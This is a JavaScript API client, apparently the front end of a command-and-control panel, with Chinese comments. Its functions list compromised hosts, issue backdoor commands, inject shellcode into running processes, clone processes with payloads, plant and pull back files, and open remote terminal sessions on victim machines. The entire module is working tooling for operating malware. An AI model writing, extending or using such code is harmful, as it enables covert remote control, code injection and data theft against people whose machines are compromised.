import request from './request'
import { hostView, sessionHostView, taskView, parseSizeText } from './normalize'
import { buildHostQuery, readHostPage } from './hostQuery'

function fileQuery(fileworker) {
  return fileworker ? '?fileworker=' + encodeURIComponent(fileworker) : ''
}

/**
 * 某监听器节点上的主机列表（服务端分页）。
 *
 * 返回 { items, total, all, online, offline, page, pageSize }：
 *   - items  当页主机
 *   - total  命中条数（关键字 + 状态），分页器用
 *   - all    关键字过滤后的台主机数
 *   - online / offline 关键字过滤后的在线 / 离线台数
 */
export async function listHostsPage(workerName, params) {
  const query = buildHostQuery(workerName, params)
  const res = await request.post('/c2/gethostinfo', {}, { params: query })
  const items = (res.data || []).map((h) => hostView(h, workerName))
  const page = readHostPage(res)
  if (!page.pageSize) page.pageSize = items.length
  return { items, ...page }
}

/**
 * 某监听器节点的会话树（入口根 + 内网子级）。
 *
 * 返回 { items, total, all, online, offline, direct, lateral, maxDepth,
 *        pageHosts, truncated, degraded, page, pageSize }：
 *   - items  当前页的入口根（children 里是内网子级）
 *   - total  命中入口根数（会话树分页器用）
 *   - all    命中主机数
 *   - truncated 主机数超过服务端上限，调用方应回退到平铺视图
 */
export async function listHostSessionTree(workerName, params) {
  const query = buildHostQuery(workerName, params)
  const res = await request.post('/c2/host/tree', {}, { params: query })
  const items = (res.data || []).map((h) => sessionHostView(h, workerName))
  return { items, ...readHostPage(res) }
}

/**
 * 拉取某节点的全部主机（按页翻到底）。
 *
 * 给「需要完整集合」的场景用（下拉选主机、给日志页筛主机名）：
 * 单次请求仍是一页，不会把整表搬进浏览器。
 */
export async function listAllHosts(workerName) {
  const size = 200
  const out = []
  for (let page = 1; ; page++) {
    const res = await listHostsPage(workerName, { page, pageSize: size })
    out.push(...res.items)
    if (!res.items.length || out.length >= res.total) break
  }
  return out
}

/** 单台主机信息 */
export async function getHost(id, workerName) {
  const res = await request.post('/c2/gethostinfobyid', { id }, {
    params: workerName ? { worker: workerName } : {}
  })
  const list = res.data || []
  return list.length ? hostView(list[0], workerName) : null
}

export function exitHost(id) {
  return request.post('/c2/hostexit', { id })
}

export function removeHost(id) {
  return request.post('/c2/hostremove', { id })
}

export function setRemark(id, remark) {
  return request.post('/c2/setremark', { id, remark })
}

export function setSleep(id, time) {
  return request.post('/c2/settime', { id, time })
}

/**
 * 任务执行日志。silent=true 用于后台轮询：失败不弹全局提示，
 * 由页面自己展示拉取状态（避免节点掉线时每 4 秒弹一次错误）。
 */
export async function getTaskLog(id, silent) {
  const res = await request.post('/c2/gettasklog', { id }, silent ? { silent: true } : {})
  return (res.data || []).map(taskView)
}

/** 列出主机上运行中的插件（0xAB list）。受理即回；结果经任务日志读取。 */
export function listHostPlugins(id) {
  return request.post('/c2/plugin/list', { id })
}

/** 终止主机上指定编号的运行中插件（0xAB kill）。 */
export function killHostPlugin(id, plugin) {
  return request.post('/c2/plugin/kill', { id, plugin: String(plugin) })
}

export function clearTaskLog(id) {
  return request.post('/c2/cleartasklog', { id })
}

/** 下发后门指令（异步任务；help/本地输出直接返回 output） */
export function runCommand(id, cmd) {
  return request.post('/c2/cmd', { id, cmd })
}

/**
 * 进程快照。fresh=true 强制下发 0xA2；否则优先返回后台缓存。
 * 响应含 data（旧格式串）、format、process_json、process_at。
 */
export function getProcessSnapshot(id, fresh, silent) {
  return request.post(
    '/c2/getproc',
    { id, fresh: fresh ? 'true' : 'false' },
    silent ? { silent: true } : {}
  )
}

/**
 * 下发分段进程注入（0xB4）。
 * fileworker 是本次载荷的落点（文件管理节点），必填：载荷在该节点上现场生成。
 */
export function injectShellcode(id, pid, fileworker) {
  return request.post('/c2/inject', { id, pid: String(pid), fileworker })
}

/**
 * 下发进程克隆任务（0xA3）：以该 PID 的映像克隆新进程并注入载荷。
 * fileworker 是本次载荷的落点（文件管理节点），必填。
 */
export function cloneProcess(id, pid, fileworker) {
  return request.post('/c2/clone', { id, pid: String(pid), fileworker })
}

/** 下发终止进程任务（0xAA，仅 admin）。 */
export function killProcess(id, pid) {
  return request.post('/c2/killproc', { id, pid: String(pid) })
}

/**
 * 主机目录列举。返回完整响应：data 为空表示已下发 0xA4，data.content 为缓存。
 * content 形如 [ [目录项], [文件项] ]，每项为 name*size*perm。
 */
export function getHostDir(id, path, isUpdate, silent) {
  return request.post(
    '/c2/getfilelist',
    {
      id,
      path,
      isupdate: isUpdate ? 'true' : 'false'
    },
    silent ? { silent: true } : {}
  )
}

export function parseHostDir(res) {
  const data = res && res.data
  if (!data || !data.content) return { cached: false, dirs: [], files: [] }
  const dirs = (data.content[0] || []).map((s) => parseEntry(s, true))
  const files = (data.content[1] || []).map((s) => parseEntry(s, false))
  return { cached: true, path: data.path || '', dirs, files }
}

function parseEntry(raw, dir) {
  const p = String(raw).split('*')
  return {
    name: p[0] || '',
    sizeText: p[1] || '-',
    size: parseSizeText(p[1]),
    perm: p[2] || '',
    dir
  }
}

export function deleteHostFile(id, path) {
  return request.post('/c2/delfileonhost', { id, target_path: path })
}

export function createHostDir(id, path, dirName, osType) {
  return request.post('/c2/createdir', {
    id,
    target_path: path,
    dir_name: dirName,
    os_type: osType
  })
}

/** 投递文件到主机：filetime 是文件节点存储分区（file 桶）的对象 key */
export function uploadToHost(id, targetPath, filename, filetime, fileworker) {
  return request.post('/c2/uploadtohost' + fileQuery(fileworker), {
    id,
    target_path: targetPath,
    filename,
    filetime
  })
}

/** 从主机回传文件到 fileworker 的 sync 分区 */
export function downloadFromHost(id, targetPath, fileworker) {
  return request.post('/c2/downfileonhost' + fileQuery(fileworker), {
    id,
    target_path: targetPath
  })
}

/**
 * 申请超级终端会话。
 *
 * master 编排：向所选终端节点（pty_worker）申请会话 → 经主机所属监听器节点下发
 * 0xB3 → 返回操作员凭证。返回的 ws_addr / operator_token 用于浏览器直连终端节点，
 * 字节流不经 master。
 *
 * @param {string} id 主机 ID
 * @param {string} worker 终端节点名（pty_worker 实例名）
 * @param {string} exec 可执行路径（缺省由 master 按平台填）
 */
export async function createPtySession(id, worker, exec) {
  const res = await request.post('/c2/pty', { id, worker, exec: exec || '' })
  const data = res.data || {}
  return {
    wsAddr: data.ws_addr || '',
    sessionId: data.session_id || '',
    operatorToken: data.operator_token || '',
    message: res.message || ''
  }
}
